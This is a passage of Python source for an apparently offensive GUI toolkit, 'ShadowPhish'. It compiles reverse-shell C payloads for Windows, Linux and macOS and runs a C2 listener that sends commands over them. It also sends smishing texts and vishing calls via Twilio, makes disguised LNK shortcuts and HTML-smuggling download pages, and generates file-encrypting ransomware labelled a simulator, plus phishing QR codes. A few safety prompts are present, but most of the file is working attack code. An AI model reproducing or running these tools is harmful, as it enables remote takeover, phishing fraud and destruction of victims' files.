        threading.Thread(target=execute, daemon=True).start()

    def generate_c2_payload(self):
        ip = self.c2_ip_input.text().strip()
        port = self.c2_port_input.text().strip()
        target_os = self.c2_os_selector.currentText()

        if not ip or not port:
            QMessageBox.warning(self, "Error", "Please enter both IP and Port.")
            return

        if not port.isdigit():
            QMessageBox.warning(self, "Error", "Port must be a number.")
            return
        port = int(port)

        # 安全：默认只绑本地；绑定全网地址时明确警告
        if ip in ("0.0.0.0", ""):
            QMessageBox.warning(self, "Warning",
                "Listener will bind to 127.0.0.1 (local only) for safety.\n"
                "Binding 0.0.0.0 exposes the shell to the whole network.")
            ip = "127.0.0.1"

        try:
            common.ensure_dirs()

            if target_os == "Windows":
                filename = "payloads/payload_windows.c"
                exe_name = "payloads/payload_windows.exe"
                payload_code = f'''
#include <winsock2.h>
#include <windows.h>
#pragma comment(lib, "ws2_32")

WSADATA wsa;
SOCKET sock;
struct sockaddr_in server;

int main() {{
    WSAStartup(MAKEWORD(2,2), &wsa);
    sock = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
    server.sin_family = AF_INET;
    server.sin_port = htons({port});
    server.sin_addr.s_addr = inet_addr("{ip}");
    connect(sock, (struct sockaddr*)&server, sizeof(server));
    STARTUPINFO si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)sock;
    CreateProcess(NULL, "cmd.exe", NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);
    return 0;
}}'''
                with open(filename, "w") as f:
                    f.write(payload_code)
                compile_cmd = ["x86_64-w64-mingw32-gcc", filename, "-o", exe_name, "-lws2_32"]

            elif target_os == "Linux":
                filename = "payloads/payload_linux.c"
                exe_name = "payloads/payload_linux"
                payload_code = f'''
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <string.h>
#include <sys/socket.h>

int main() {{
    int sock;
    struct sockaddr_in attacker;

    sock = socket(AF_INET, SOCK_STREAM, 0);
    attacker.sin_family = AF_INET;
    attacker.sin_port = htons({port});
    attacker.sin_addr.s_addr = inet_addr("{ip}");

    connect(sock, (struct sockaddr *)&attacker, sizeof(attacker));

    dup2(sock, 0); // STDIN
    dup2(sock, 1); // STDOUT
    dup2(sock, 2); // STDERR

    execl("/bin/sh", "sh", NULL);
    return 0;
}}'''
                with open(filename, "w") as f:
                    f.write(payload_code)
                compile_cmd = ["gcc", filename, "-o", exe_name]

            elif target_os == "macOS":
                filename = "payloads/payload_macos.c"
                exe_name = "payloads/payload_macos"
                payload_code = f'''
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <string.h>
#include <sys/socket.h>

int main() {{
    int sock;
    struct sockaddr_in attacker;

    sock = socket(AF_INET, SOCK_STREAM, 0);
    attacker.sin_family = AF_INET;
    attacker.sin_port = htons({port});
    attacker.sin_addr.s_addr = inet_addr("{ip}");

    connect(sock, (struct sockaddr *)&attacker, sizeof(attacker));

    dup2(sock, 0); // STDIN
    dup2(sock, 1); // STDOUT
    dup2(sock, 2); // STDERR

    execl("/bin/zsh", "zsh", NULL);
    return 0;
}}'''
                with open(filename, "w") as f:
                    f.write(payload_code)
                compile_cmd = ["clang", filename, "-o", exe_name]

            # Compilation (list form, no shell=True -> 无命令注入面)
            result = subprocess.run(compile_cmd, capture_output=True, text=True)
            if result.returncode == 0:
                QMessageBox.information(self, "Success", "Payload compiled successfully.")
                
                # ✅ Update default commands for the selected platform
                selected_platform = self.c2_platform_selector.currentText()
                self.update_default_commands(selected_platform)
                
                # ✅ Start the listener
                self.start_listener(ip, port)
            else:
                QMessageBox.critical(self, "Error", f"Compilation error:\n{result.stderr}")

        except Exception as e:
            QMessageBox.critical(self, "Error", f"Failed to generate payload:\n{str(e)}")


    def start_listener(self, ip, port):
        def listener():
            self.listener_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.listener_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.listener_socket.bind((ip, port))
            self.listener_socket.listen(1)
            QTimer.singleShot(0, lambda: self.c2_terminal.append("[+] Waiting for connection..."))
            self.client_socket, addr = self.listener_socket.accept()
            QTimer.singleShot(0, lambda a=addr: self.c2_terminal.append(f"[+] Connected to: {a}\n"))
            while True:
                try:
                    output = self.client_socket.recv(4096).decode(errors='ignore')
                    if output:
                        QTimer.singleShot(0, lambda o=output: self.c2_terminal.append(o))
                except:
                    break

        threading.Thread(target=listener, daemon=True).start()

    def send_c2_command(self, command):
        if self.client_socket:
            try:
                self.client_socket.sendall((command + "\n").encode())
                self.manual_cmd.clear()
            except Exception as e:
                self.c2_terminal.append(f"[Error sending command]: {str(e)}")
        else:
            self.c2_terminal.append("[!] No client connected yet.")

    def update_default_commands(self, platform):
        # Remove old buttons
        for btn in self.cmd_buttons:
            btn.deleteLater()
        self.cmd_buttons.clear()

        if platform == "Windows":
            commands = ["whoami", "ipconfig", "dir", "tasklist", "powershell"]
        elif platform == "Linux":
            commands = ["whoami", "ifconfig", "ls", "ps aux", "uname -a"]
        elif platform == "macOS":
            commands = ["whoami", "ifconfig", "ls", "ps -ax", "sw_vers"]

        for cmd in commands:
            btn = QPushButton(f"Run: {cmd}")
            btn.clicked.connect(lambda checked=False, c=cmd: self.send_c2_command(c))
            self.cmds_layout.addWidget(btn)
            self.cmd_buttons.append(btn)

    def select_audio_file(self):
        from PySide2.QtWidgets import QFileDialog
        file_path, _ = QFileDialog.getOpenFileName(self, "Select Audio File", "", "Audio Files (*.mp3 *.wav)")
        if file_path:
            self.gsm_audio_path.setText(file_path)

    def _local_ip(self):
        import socket
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(("8.8.8.8", 80))
            return s.getsockname()[0]
        except Exception:
            return "127.0.0.1"
        finally:
            s.close()

    def send_gsm_action(self):
        from twilio.rest import Client
        import os
        import random

        sid = self.twilio_sid_input.text().strip()
        token = self.twilio_token_input.text().strip()
        from_number = self.twilio_from_input.text().strip()
        to_number = self.gsm_number_input.text().strip()
        action_type = self.gsm_type_selector.currentText()
        message = self.gsm_msg_input.toPlainText().strip()
        audio_url = self.gsm_audio_path.text().strip()
        dry_run = self.gsm_dryrun_checkbox.isChecked()

        if not sid or not token or not from_number:
            QMessageBox.warning(self, "Error", "Please fill in Twilio credentials (SID, Token, and From Number).")
            return

        if not to_number:
            QMessageBox.warning(self, "Error", "Please enter the destination phone number.")
            return

        # Dry-run：只预览，不真正发送 / 不产生费用
        if dry_run:
            preview = (f"[DRY-RUN] 不会真正发送，也不产生费用\n"
                       f"  类型: {action_type}\n  发件人: {from_number}\n  收件人: {to_number}\n")
            if "Smishing" in action_type:
                preview += f"  短信内容: {message or '(空)'}\n"
            else:
                preview += f"  音频: {audio_url or '(空)'}\n"
            self.gsm_status.setText(preview)
            return

        try:
            client = Client(sid, token)

            if "Smishing" in action_type:
                if not message:
                    QMessageBox.warning(self, "Error", "Please enter the SMS message.")
                    return

                msg_response = client.messages.create(
                    body=message,
                    from_=from_number,
                    to=to_number
                )
                self.gsm_status.setText(f"✅ SMS successfully sent! SID: {msg_response.sid}")

            elif "Vishing" in action_type:
                resolved_url = audio_url
                if not audio_url.startswith("http"):
                    if os.path.exists(audio_url):
                        # 本地音频：起临时 HTTP 服务托管，供 Twilio <Play> 拉取
                        import http.server, socketserver, functools, threading
                        srv_port = random.randint(9000, 9999)
                        directory = os.path.dirname(audio_url) or "."
                        handler = functools.partial(
                            http.server.SimpleHTTPRequestHandler, directory=directory)
                        srv = socketserver.TCPServer(("", srv_port), handler)
                        threading.Thread(target=srv.serve_forever, daemon=True).start()
                        resolved_url = f"http://{self._local_ip()}:{srv_port}/{os.path.basename(audio_url)}"
                    else:
                        QMessageBox.warning(self, "Error",
                            "请提供有效音频 URL（https://...）或已存在的本地音频文件。")
                        return

                call = client.calls.create(
                    twiml=f'<Response><Play>{resolved_url}</Play></Response>',
                    from_=from_number,
                    to=to_number
                )
                self.gsm_status.setText(f"📞 Call successfully started! SID: {call.sid}")

        except Exception as e:
            QMessageBox.critical(self, "Error", f"Failed to send:\n{str(e)}")


    def generate_apt_chain(self):
        apt = self.apt_selector.currentText()
        chains = {
            "APT29": [
                "Spear Phishing Attachment (T1566.001)",
                "Malicious DOC with Macro",
                "PowerShell Downloader",
                "Command & Control Channel (HTTPS)",
                "Credential Dumping (T1003)"
            ],
            "FIN7": [
                "Spear Phishing Link (T1566.002)",
                "HTA Dropper Executed via wscript",
                "C2 with Empire Framework",
                "Credential Access using mimikatz",
                "Persistence via Registry Run Key"
            ],
            "APT41": [
                "Phishing with PDF",
                "DLL Sideloading",
                "Cobalt Strike Beacon",
                "Lateral Movement via RDP",
                "Exfiltration via Cloud API"
            ]
        }

        template = chains.get(apt, [])
        if template:
            self.apt_output.setPlainText(" → ".join(template))
            self.apt_status.setText(f"✅ Attack chain for {apt} generated.")
        else:
            self.apt_output.clear()
            self.apt_status.setText("❌ Error: Unrecognized APT.")

    def generate_lnk_malware(self):
        try:
            import pythoncom
            from win32com.client import Dispatch
        except ImportError:
            QMessageBox.critical(self, "Error",
                "pywin32 未安装（此功能仅 Windows 可用）。\n请运行: pip install pywin32")
            return

        target = self.lnk_payload_input.text().strip()
        name = self.lnk_name_input.text().strip()
        icon = self.lnk_icon_input.text().strip()
        output = self.lnk_output_dir.text().strip()
        hidden = self.lnk_hidden_checkbox.isChecked()

        if not all([target, name, output]):
            QMessageBox.warning(self, "Error", "Please fill in all required fields.")
            return

        try:
            shortcut = Dispatch("WScript.Shell").CreateShortcut(os.path.join(output, name))
            shortcut.TargetPath = target
            shortcut.WorkingDirectory = os.path.dirname(target)

            if icon:
                shortcut.IconLocation = icon

            if hidden:
                shortcut.WindowStyle = 7  # Minimized (invisible)

            shortcut.Save()
            self.lnk_status.setText(f"✅ Shortcut created at: {os.path.join(output, name)}")
        except Exception as e:
            self.lnk_status.setText(f"❌ Error: {str(e)}")

    def select_icon_file(self):
        from PySide2.QtWidgets import QFileDialog
        file_path, _ = QFileDialog.getOpenFileName(self, "Select Icon File", "", "Icons (*.ico)")
        if file_path:
            self.lnk_icon_input.setText(file_path)

    def select_output_folder(self):
        from PySide2.QtWidgets import QFileDialog
        folder_path = QFileDialog.getExistingDirectory(self, "Select Output Folder")
        if folder_path:
            self.lnk_output_dir.setText(folder_path)

    def select_htmlsm_file(self):
        path, _ = QFileDialog.getOpenFileName(self, "Select File for HTML Smuggling", "", "All Files (*)")
        if path:
            self.htmlsm_file_input.setText(path)

    def generate_htmlsm(self):
        import base64
        import os

        file_path = self.htmlsm_file_input.text().strip()
        image_url = self.htmlsm_image_url.text().strip() or "https://i.natgeofe.com/n/548467d8-c5f1-4551-9f58-6817a8d2c45e/NationalGeographic_2572187_square.jpg"
        download_name = self.htmlsm_output_filename.text().strip()
        mode = self.htmlsm_mode_selector.currentText()

        if not os.path.exists(file_path):
            QMessageBox.warning(self, "Error", "Selected file not found.")
            return

        try:
            with open(file_path, "rb") as f:
                b64_data = base64.b64encode(f.read()).decode()

            if mode == "Click on Image":
                html_template = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Click to Download</title>
    <style>
        body {{ font-family: Arial, sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; }}
        .container {{ text-align: center; }}
        img {{ width: 200px; cursor: pointer; }}
    </style>
</head>
<body>
<div class="container">
    <h3>Click on the Image!</h3>
    <img src="{image_url}" alt="Click to download" onclick="initiateDownload()" />
</div>
<script>
(function() {{
    function b64ToBuf(b64) {{
        var bin = atob(b64), len = bin.length, buf = new Uint8Array(len);
        for (var i = 0; i < len; i++) buf[i] = bin.charCodeAt(i);
        return buf;
    }}
    window.initiateDownload = function() {{
        var data = `{b64_data}`;
        var blobData = b64ToBuf(data);
        var blob = new Blob([blobData], {{ type: 'application/octet-stream' }});
        var link = document.createElement('a');
        link.style.display = 'none';
        document.body.appendChild(link);
        var url = window.URL.createObjectURL(blob);
        link.href = url;
        link.download = '{download_name}';
        link.click();
        setTimeout(function() {{
            window.URL.revokeObjectURL(url);
            document.body.removeChild(link);
        }}, 100);
    }};
}})();
</script>
</body>
</html>"""
            else:  # Automatic Download
                html_template = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Download Starting...</title>
    <script>
    (function() {{
        function b64ToBuf(b64) {{
            var bin = atob(b64), len = bin.length, buf = new Uint8Array(len);
            for (var i = 0; i < len; i++) buf[i] = bin.charCodeAt(i);
            return buf;
        }}
        window.onload = function() {{
            var data = `{b64_data}`;
            var blobData = b64ToBuf(data);
            var blob = new Blob([blobData], {{ type: 'application/octet-stream' }});
            var link = document.createElement('a');
            link.style.display = 'none';
            document.body.appendChild(link);
            var url = window.URL.createObjectURL(blob);
            link.href = url;
            link.download = '{download_name}';
            link.click();
            setTimeout(function() {{
                window.URL.revokeObjectURL(url);
                document.body.removeChild(link);
            }}, 100);
        }};
    }})();
    </script>
</head>
<body>
<h3>Download Starting...</h3>
</body>
</html>"""

            common.ensure_dirs()
            html_path = os.path.join(common.OUTPUTS_DIR, "html_smuggling.html")
            with open(html_path, "w", encoding="utf-8") as f:
                f.write(html_template)

            self.htmlsm_status.setText(f"✅ HTML Smuggling file generated at: {html_path}")
            QMessageBox.information(self, "Success", f"HTML saved as:\n{html_path}")
            self.htmlsm_open_btn.setEnabled(True)
            self.generated_html_path = html_path

        except Exception as e:
            self.htmlsm_status.setText(f"❌ Error: {str(e)}")
            QMessageBox.critical(self, "Error", f"Failed to generate HTML:\n{str(e)}")

    def open_htmlsm_in_browser(self):
        import webbrowser
        import os

        if hasattr(self, "generated_html_path") and os.path.exists(self.generated_html_path):
            try:
                webbrowser.open_new_tab(f"file://{os.path.abspath(self.generated_html_path)}")
            except Exception as e:
                QMessageBox.critical(self, "Error", f"Failed to open in browser:\n{str(e)}")
        else:
            QMessageBox.warning(self, "Error", "HTML file not found to open.")


    def generate_sim_ransomware(self):
        import os
        import subprocess
        from PySide2.QtWidgets import QMessageBox

        name = self.ransomware_name_input.text().strip() or "SimRansom"
        key_text = self.ransomware_key_input.text().strip()
        cipher_type = self.ransomware_cipher_selector.currentText()
        target_os = self.ransomware_os_selector.currentText()  # "Linux" or "Windows"

        if not key_text:
            QMessageBox.warning(self, "Error", "Please enter a key (e.g., TopSecret123).")
            return

        key = key_text.encode("utf-8")
        key_len = len(key)
        key_array = ', '.join(str(b) for b in key)

        os.makedirs("sim_ransomware", exist_ok=True)

        encryptor_path = f"sim_ransomware/{name}_encryptor_{target_os.lower()}.c"
        decryptor_path = f"sim_ransomware/{name}_decryptor_{target_os.lower()}.c"
        exe_ext = ".exe" if target_os == "Windows" else ""
        exe_path = f"sim_ransomware/{name}_{target_os.lower()}{exe_ext}"

        # Path separator
        path_sep = "\\" if target_os == "Windows" else "/"

        # Cipher selection
        if cipher_type == "RC4":
            cipher_func = f"""
void rc4(unsigned char* data, int len, unsigned char* key, int klen) {{
    unsigned char S[256];
    for (int i = 0; i < 256; i++) S[i] = i;

    int j = 0;
    for (int i = 0; i < 256; i++) {{
        j = (j + S[i] + key[i % klen]) % 256;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    }}

    int i = 0; j = 0;
    for (int n = 0; n < len; n++) {{
        i = (i + 1) % 256;
        j = (j + S[i]) % 256;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
        data[n] ^= S[(S[i] + S[j]) % 256];
    }}
}}
"""
            crypto_call = "rc4(buffer, len, key, key_len);"

        else:  # XOR
            cipher_func = f"""
void xor_cipher(unsigned char* data, int len, unsigned char* key, int klen) {{
    for (int i = 0; i < len; i++) {{
        data[i] ^= key[i % klen];
    }}
}}
"""
            crypto_call = "xor_cipher(buffer, len, key, key_len);"

        # Base ransomware logic
        base_code = f'''#define _CRT_SECURE_NO_WARNINGS
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>

unsigned char key[] = {{{key_array}}};
int key_len = {key_len};

{cipher_func}

void process_file(const char* filepath) {{
    FILE* f = fopen(filepath, "rb");
    if (!f) return;
    fseek(f, 0, SEEK_END);
    long len = ftell(f);
    rewind(f);

    unsigned char* buffer = malloc(len);
    fread(buffer, 1, len, f);
    fclose(f);

    {crypto_call}

    FILE* out = fopen(filepath, "wb");
    fwrite(buffer, 1, len, out);
    fclose(out);
    free(buffer);
}}

void walk(const char* path) {{
    struct dirent* entry;
    DIR* dp = opendir(path);
    if (!dp) return;

    while ((entry = readdir(dp))) {{
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) continue;
        char fullpath[1024];
        snprintf(fullpath, sizeof(fullpath), "%s{path_sep}%s", path, entry->d_name);

        struct stat st;
        if (stat(fullpath, &st) == 0 && S_ISDIR(st.st_mode)) {{
            walk(fullpath);
        }} else {{
            process_file(fullpath);
        }}
    }}
    closedir(dp);
}}

int main(int argc, char* argv[]) {{
    if (argc != 2) {{
        printf("Usage: %s <folder>\\n", argv[0]);
        return 1;
    }}
    walk(argv[1]);
    return 0;
}}'''

        # 生成源码（解密器不再明文落盘密钥；默认目标为 sandbox/）
        try:
            common.ensure_dirs()
            enc_src, enc_file = common.build_ransomware_source(
                name, key_text, cipher_type, target_os, mode="encrypt")
            dec_src, dec_file = common.build_ransomware_source(
                name, key_text, cipher_type, target_os, mode="decrypt")
            enc_path = os.path.join(common.SIM_RANSOMWARE_DIR, enc_file)
            dec_path = os.path.join(common.SIM_RANSOMWARE_DIR, dec_file)
            with open(enc_path, "w") as f:
                f.write(enc_src)
            with open(dec_path, "w") as f:
                f.write(dec_src)

            reply = QMessageBox.warning(
                self, "确认",
                "⚠️ 这是模拟器，生成的程序会加密你传入的文件夹。\n"
                "仅限在 sandbox/ 目录内测试，切勿对真实数据运行。\n"
                f"加密源码: {enc_path}\n解密源码: {dec_path}\n是否继续编译？",
                QMessageBox.Yes | QMessageBox.No)
            if reply != QMessageBox.Yes:
                return

            compiler = "x86_64-w64-mingw32-gcc" if target_os == "Windows" else "gcc"
            exe_path = os.path.join(common.SIM_RANSOMWARE_DIR,
                                    f"{name}_{target_os.lower()}.exe" if target_os == "Windows"
                                    else f"{name}_{target_os.lower()}")
            result = subprocess.run([compiler, enc_path, "-o", exe_path],
                                    capture_output=True, text=True)
            if result.returncode == 0:
                QMessageBox.information(self, "Success",
                    f"✅ {target_os} simulator compiled:\n{exe_path}\n"
                    f"(Decryptor source: {dec_path})")
            else:
                QMessageBox.warning(self, "Warning",
                    f"⚠️ 源码已生成，但编译失败:\n{result.stderr}")
        except Exception as e:
            QMessageBox.warning(self, "Error", f"Compilation error: {str(e)}")


    def generate_sim_decryptor(self):
        import os
        import subprocess
        from PySide2.QtWidgets import QMessageBox

        name = self.decryptor_name_input.text().strip() or "SimRansom"
        key_text = self.decryptor_key_input.text().strip()
        cipher_type = self.decryptor_cipher_selector.currentText()
        os_target = self.decryptor_os_selector.currentText()  # "Windows" or "Linux"

        if not key_text:
            QMessageBox.warning(self, "Error", "Please enter the key used in the ransomware (plain text).")
            return

        key = key_text.encode("utf-8")
        key_len = len(key)
        key_array = ', '.join(str(b) for b in key)

        os.makedirs("sim_ransomware", exist_ok=True)
        decryptor_path = f"sim_ransomware/{name}_decryptor_{os_target.lower()}.c"
        exe_path = f"sim_ransomware/{name}_decryptor_{os_target.lower()}.exe" if os_target == "Windows" else f"sim_ransomware/{name}_decryptor_{os_target.lower()}"

        sep = "\\" if os_target == "Windows" else "/"

        # Cipher logic
        if cipher_type == "RC4":
            cipher_func = f"""
void rc4(unsigned char* data, int len, unsigned char* key, int klen) {{
    unsigned char S[256];
    for (int i = 0; i < 256; i++) S[i] = i;

    int j = 0;
    for (int i = 0; i < 256; i++) {{
        j = (j + S[i] + key[i % klen]) % 256;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
    }}

    int i = 0; j = 0;
    for (int n = 0; n < len; n++) {{
        i = (i + 1) % 256;
        j = (j + S[i]) % 256;
        unsigned char tmp = S[i]; S[i] = S[j]; S[j] = tmp;
        data[n] ^= S[(S[i] + S[j]) % 256];
    }}
}}
"""
            crypto_call = "rc4(buffer, len, key, key_len);"
        else:  # XOR
            cipher_func = f"""
void xor_cipher(unsigned char* data, int len, unsigned char* key, int klen) {{
    for (int i = 0; i < len; i++) {{
        data[i] ^= key[i % klen];
    }}
}}
"""
            crypto_call = "xor_cipher(buffer, len, key, key_len);"

        # Full C code template
        code = f'''#define _CRT_SECURE_NO_WARNINGS
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>

unsigned char key[] = {{{key_array}}};
int key_len = {key_len};

{cipher_func}

void process_file(const char* filepath) {{
    FILE* f = fopen(filepath, "rb");
    if (!f) return;
    fseek(f, 0, SEEK_END);
    long len = ftell(f);
    rewind(f);

    unsigned char* buffer = malloc(len);
    fread(buffer, 1, len, f);
    fclose(f);

    {crypto_call}

    FILE* out = fopen(filepath, "wb");
    fwrite(buffer, 1, len, out);
    fclose(out);
    free(buffer);
}}

void walk(const char* path) {{
    struct dirent* entry;
    DIR* dp = opendir(path);
    if (!dp) return;

    while ((entry = readdir(dp))) {{
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) continue;
        char fullpath[1024];
        snprintf(fullpath, sizeof(fullpath), "%s{sep}%s", path, entry->d_name);

        struct stat st;
        if (stat(fullpath, &st) == 0 && S_ISDIR(st.st_mode)) {{
            walk(fullpath);
        }} else {{
            process_file(fullpath);
        }}
    }}
    closedir(dp);
}}

int main(int argc, char* argv[]) {{
    if (argc != 2) {{
        printf("Usage: %s <folder>\\n", argv[0]);
        return 1;
    }}
    walk(argv[1]);
    return 0;
}}'''

        # 生成解密器源码（密钥不落盘）
        try:
            common.ensure_dirs()
            dec_src, dec_file = common.build_ransomware_source(
                name, key_text, cipher_type, os_target, mode="decrypt")
            dec_path = os.path.join(common.SIM_RANSOMWARE_DIR, dec_file)
            with open(dec_path, "w") as f:
                f.write(dec_src)
            compiler = "x86_64-w64-mingw32-gcc" if os_target == "Windows" else "gcc"
            exe_path = os.path.join(common.SIM_RANSOMWARE_DIR,
                                    f"{name}_decryptor_{os_target.lower()}.exe" if os_target == "Windows"
                                    else f"{name}_decryptor_{os_target.lower()}")
            result = subprocess.run([compiler, dec_path, "-o", exe_path],
                                    capture_output=True, text=True)
            if result.returncode == 0:
                QMessageBox.information(self, "Success",
                    f"✅ Decryptor for {os_target} generated: {exe_path}")
            else:
                QMessageBox.warning(self, "Warning",
                    f"⚠️ Source code created, but failed to compile:\n{result.stderr}")
        except Exception as e:
            QMessageBox.critical(self, "Error", f"Compilation error: {str(e)}")

    def generate_phishing_qrcode(self):
        import qrcode
        from PySide2.QtGui import QImage, QPixmap
        from io import BytesIO

        url = self.qr_url_input.text().strip()
        if not url:
            QMessageBox.warning(self, "Error", "Please enter the target URL.")
            return

        try:
            qr = qrcode.QRCode(
                version=1,
                error_correction=qrcode.constants.ERROR_CORRECT_L,
                box_size=8,
                border=4,
            )
            qr.add_data(url)
            qr.make(fit=True)

            img = qr.make_image(fill_color="black", back_color="white").convert("RGB")
            buffer = BytesIO()
            img.save(buffer, format="PNG")
            qt_img = QImage.fromData(buffer.getvalue())
            pixmap = QPixmap.fromImage(qt_img)

            self.qr_img_data = img  # Store PIL image for later saving
            self.qr_image_label.setPixmap(pixmap)
            self.qr_save_btn.setEnabled(True)

        except Exception as e:
            QMessageBox.critical(self, "Error", f"Failed to generate QR Code:\n{str(e)}")

    def save_qrcode_image(self):
        if hasattr(self, "qr_img_data"):
            from PySide2.QtWidgets import QFileDialog
            path, _ = QFileDialog.getSaveFileName(self, "Save QR Code", "phish_qrcode.png", "PNG (*.png)")
            if path:
                try:
                    self.qr_img_data.save(path)
                    QMessageBox.information(self, "Saved", f"QR Code successfully saved to:\n{path}")
                except Exception as e:
                    QMessageBox.critical(self, "Error", f"Failed to save QR Code:\n{str(e)}")
        else:
            QMessageBox.warning(self, "Error", "No QR Code has been generated yet.")

    def tr(self, key):
        return self.translations.get(key, key)

import asyncio
import edge_tts

async def generate_cloned_voice(text, voice="en-US-GuyNeural", output_file="outputs/cloned_voice.mp3"):
    communicate = edge_tts.Communicate(text, voice)
    await communicate.save(output_file)
    return output_file

if __name__ == "__main__":
    startup_guard()

    app = QApplication(sys.argv)
    apply_dark_theme(app)

    splash = ShadowPhishSplash()
    splash.show()

    def start_main():
        window = DarkThemeApp()
        window.show()
        splash.finish(window)

    QTimer.singleShot(2500, start_main)

    sys.exit(app.exec_())
